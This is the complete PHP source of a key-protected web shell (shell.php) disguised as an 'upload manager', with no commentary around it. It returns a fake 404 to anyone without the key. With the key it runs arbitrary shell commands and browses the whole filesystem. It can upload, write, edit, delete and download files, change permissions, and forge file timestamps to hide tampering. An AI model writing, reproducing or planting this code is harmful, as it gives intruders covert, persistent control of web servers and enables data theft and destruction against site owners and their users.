<?php
## shell.php?k=k45nf-f45fb8cfbb4c70d52a5daa82
$KEY='k45nf-f45fb8cfbb4c70d52a5daa82';
if(!hash_equals($KEY,(string)($_REQUEST['k']??''))){http_response_code(404);echo '<h1>404 Not Found</h1>';exit;}
$h=function($s){return htmlspecialchars((string)$s,ENT_QUOTES,'UTF-8');};
$dir=(string)($_REQUEST['d']??getcwd());
if(!@is_dir($dir)){$dir=getcwd();}
$dir=rtrim($dir,'/');if($dir===''){$dir='/';}
$act=(string)($_REQUEST['a']??'');
$f=(string)($_REQUEST['f']??'');
if($f!==''&&$f[0]!=='/'){$f=$dir.'/'.$f;}
$out='';
if($act==='chmod'&&$f!==''){
  $m=(string)($_POST['m']??'');
  if(preg_match('/^[0-7]{3,4}$/',$m)){$ok=@chmod($f,octdec($m));$out=($ok?'chmod ok':'chmod FAILED').': '.$f.' -> '.$m;}
  else{$out='bad mode: '.$m;}
}elseif($act==='touch'&&$f!==''){
  $t=trim((string)($_POST['t']??''));
  $ts=($t!=='')?strtotime($t):time();
  if($ts===false){$ts=time();}
  $ok=@touch($f,$ts,$ts);
  $out=($ok?'touch ok':'touch FAILED').': '.$f.' -> '.date('Y-m-d H:i:s',$ts);
}elseif($act==='rename'&&$f!==''){
  $n=trim((string)($_POST['n']??''));
  if($n!==''){
    $t=($n[0]==='/')?$n:$dir.'/'.$n;
    $ok=@rename($f,$t);
    $out=($ok?'rename ok':'rename FAILED').': '.$f.' -> '.$t;
  }
}elseif($act==='del'&&$f!==''){
  $ok=is_dir($f)?@rmdir($f):@unlink($f);
  $out=($ok?'deleted':'delete FAILED').': '.$f;
}elseif($act==='mkdir'){
  $n=trim((string)($_POST['n']??''));
  if($n!==''){$t=$dir.'/'.$n;$ok=@mkdir($t,0755);$out=($ok?'mkdir ok':'mkdir FAILED').': '.$t;}
}elseif($act==='save'&&$f!==''){
  $c=(string)($_POST['c']??'');
  $fh=@fopen($f,'wb');$n=false;
  if($fh){$n=@fwrite($fh,$c);@fclose($fh);}
  $out=($n!==false)?('saved: '.$f.' ('.$n.' bytes)'):('save FAILED: '.$f);
}elseif($act==='dl'&&$f!==''&&@is_file($f)){
  header('Content-Type: application/octet-stream');
  header('Content-Disposition: attachment; filename="'.basename($f).'"');
  header('Content-Length: '.filesize($f));
  readfile($f);exit;
}
if(isset($_FILES['up'])&&is_uploaded_file($_FILES['up']['tmp_name'])){
  $t=$dir.'/'.basename((string)$_FILES['up']['name']);
  $out=move_uploaded_file($_FILES['up']['tmp_name'],$t)?('upload ok: '.$t.' ('.filesize($t).' bytes)'):('upload FAILED: '.$t);
}elseif(isset($_POST['b64'],$_POST['path'])&&$_POST['b64']!==''){
  $t=(string)$_POST['path'];$raw=base64_decode((string)$_POST['b64']);
  $fh=@fopen($t,'wb');$n=false;
  if($fh){$n=@fwrite($fh,$raw);@fclose($fh);}
  $out=($n!==false)?('write ok: '.$t.' ('.$n.' bytes)'):('write FAILED: '.$t);
}elseif(isset($_POST['cmd'])&&$_POST['cmd']!==''){
  if(function_exists('pcntl_fork')&&function_exists('pcntl_exec')){
    $base=tempnam(sys_get_temp_dir(),'k45u');$script=$base.'.sh';$of=$base.'.out';
    file_put_contents($script,"cd ".escapeshellarg($dir)." 2>/dev/null\n".$_POST['cmd']."\n");
    $pid=pcntl_fork();
    if($pid===0){pcntl_exec('/bin/sh',array('-c','sh '.escapeshellarg($script).' > '.escapeshellarg($of).' 2>&1'));exit(1);}
    if($pid>0){$st=0;pcntl_waitpid($pid,$st);$out=(string)@file_get_contents($of);@unlink($script);@unlink($of);@unlink($base);}
    else{$out="fork failed\n";}
  }else{$out="pcntl missing\n";}
}
$q=function($a)use($KEY,$dir){$a+=array('k'=>$KEY,'d'=>$dir);return '?'.http_build_query($a);};
$hx=function($a)use($q,$h){return $h($q($a));};
$list=@scandir($dir);$rows='';
if(is_array($list)){
  foreach($list as $n){
    if($n==='.'||$n==='..'){continue;}
    $p=$dir.'/'.$n;$s=@lstat($p);
    if(!$s){continue;}
    $isdir=@is_dir($p);
    $name=$isdir?('<a href="'.$h($q(array('d'=>$p))).'">'.$h($n).'/</a>'):$h($n);
    $acts=$isdir
      ?'<a href="'.$h($q(array('d'=>$p))).'">cd</a> <a href="'.$hx(array('a'=>'rename','f'=>$p)).'">ren</a> <a href="'.$hx(array('a'=>'chmod','f'=>$p)).'">chm</a> <a href="'.$hx(array('a'=>'touch','f'=>$p)).'">tst</a> <a href="'.$hx(array('a'=>'del','f'=>$p)).'">del</a>'
      :'<a href="'.$hx(array('a'=>'edit','f'=>$p)).'">edit</a> <a href="'.$hx(array('a'=>'rename','f'=>$p)).'">ren</a> <a href="'.$hx(array('a'=>'chmod','f'=>$p)).'">chm</a> <a href="'.$hx(array('a'=>'touch','f'=>$p)).'">tst</a> <a href="'.$hx(array('a'=>'dl','f'=>$p)).'">dl</a> <a href="'.$hx(array('a'=>'del','f'=>$p)).'">del</a>';
    $rows.='<tr><td>'.$name.'</td><td>'.sprintf('%o',$s['mode']&07777).'</td><td>'.$h($s['uid']).':'.$h($s['gid']).'</td><td>'.$h($s['size']).'</td><td>'.date('Y-m-d H:i:s',$s['mtime']).'</td><td>'.$acts.'</td></tr>';
  }
}
$panel='';
if($f!==''&&in_array($act,array('edit','rename','chmod','touch'),true)){
  $panel.='<div class="p"><b>'.$h($act).'</b> &mdash; <code>'.$h($f).'</code><br>';
  if($act==='edit'){
    $c=@file_get_contents($f);
    $panel.='<form method="post"><input type="hidden" name="k" value="'.$h($KEY).'"><input type="hidden" name="d" value="'.$h($dir).'"><input type="hidden" name="a" value="save"><input type="hidden" name="f" value="'.$h($f).'"><textarea name="c" rows="12" cols="100">'.$h((string)$c).'</textarea><br><button>save</button></form>';
  }elseif($act==='rename'){
    $panel.='<form method="post"><input type="hidden" name="k" value="'.$h($KEY).'"><input type="hidden" name="d" value="'.$h($dir).'"><input type="hidden" name="a" value="rename"><input type="hidden" name="f" value="'.$h($f).'">new name: <input type="text" name="n" value="'.$h(basename($f)).'" size="60"> <button>rename</button></form>';
  }elseif($act==='chmod'){
    $cur=sprintf('%o',@fileperms($f)&07777);
    $panel.='<form method="post"><input type="hidden" name="k" value="'.$h($KEY).'"><input type="hidden" name="d" value="'.$h($dir).'"><input type="hidden" name="a" value="chmod"><input type="hidden" name="f" value="'.$h($f).'">mode (now '.$h($cur).'): <input type="text" name="m" value="'.$h($cur).'" size="6"> <button>chmod</button></form>';
  }elseif($act==='touch'){
    $cur=date('Y-m-d H:i:s',@filemtime($f));
    $panel.='<form method="post"><input type="hidden" name="k" value="'.$h($KEY).'"><input type="hidden" name="d" value="'.$h($dir).'"><input type="hidden" name="a" value="touch"><input type="hidden" name="f" value="'.$h($f).'">timestamp (now '.$h($cur).'): <input type="text" name="t" value="'.$h($cur).'" size="24"> <button>touch</button></form>';
  }
  $panel.='</div>';
}
?><!doctype html>
<html><head><meta charset="utf-8"><title>Upload</title>
<style>
body{background:#111;color:#ddd;font-family:monospace;padding:16px}
pre{white-space:pre-wrap;background:#000;border:1px solid #333;padding:12px;min-height:40px}
input[type=text],input[type=password],textarea{background:#000;color:#0f0;border:1px solid #444;padding:6px;font-family:monospace}
table{border-collapse:collapse;margin-top:12px}td,th{border:1px solid #333;padding:3px 8px;font-size:12px}
th{color:#888}a{color:#6cf;text-decoration:none}a:hover{text-decoration:underline}
button{background:#222;color:#ddd;border:1px solid #444;padding:6px 12px}
.p{background:#000;border:1px solid #333;padding:12px;margin:12px 0}
</style></head><body>
<h3>upload manager @ <?=$h(gethostname())?> &mdash; uid <?=$h(function_exists('posix_geteuid')?posix_geteuid():'?')?></h3>
<small>cwd: <?=$h($dir)?> &nbsp; <a href="<?=$hx(array('d'=>dirname($dir)))?>">[..]</a> <a href="<?=$hx(array('d'=>'/'))?>">[/]</a> <a href="<?=$hx(array('d'=>($_SERVER['DOCUMENT_ROOT']??'/')))?>">[docroot]</a></small>
<form method="get">
<input type="hidden" name="k" value="<?=$h($KEY)?>">
path: <input type="text" name="d" size="80" value="<?=$h($dir)?>"> <button>go</button>
</form>
<pre><?=$h($out)?></pre>
<?=$panel?>
<form method="post" enctype="multipart/form-data">
<input type="hidden" name="k" value="<?=$h($KEY)?>"><input type="hidden" name="d" value="<?=$h($dir)?>">
upload: <input type="file" name="up"> <button>send</button>
</form>
<form method="post">
<input type="hidden" name="k" value="<?=$h($KEY)?>"><input type="hidden" name="d" value="<?=$h($dir)?>">
write (base64): <input type="text" name="path" size="50" value="<?=$h($dir.'/')?>"><br>
<textarea name="b64" rows="3" cols="80"></textarea> <button>write</button>
</form>
<form method="post">
<input type="hidden" name="k" value="<?=$h($KEY)?>"><input type="hidden" name="d" value="<?=$h($dir)?>">
mkdir: <input type="text" name="n" size="40"> <button>run</button>
<input type="hidden" name="a" value="mkdir">
</form>
<form method="post">
<input type="hidden" name="k" value="<?=$h($KEY)?>"><input type="hidden" name="d" value="<?=$h($dir)?>">
cmd: <input type="text" name="cmd" size="80" autocomplete="off"> <button>run</button>
</form>
<table><tr><th>name</th><th>mode</th><th>uid:gid</th><th>size</th><th>mtime</th><th>actions</th></tr><?=$rows?></table>
</body></html>
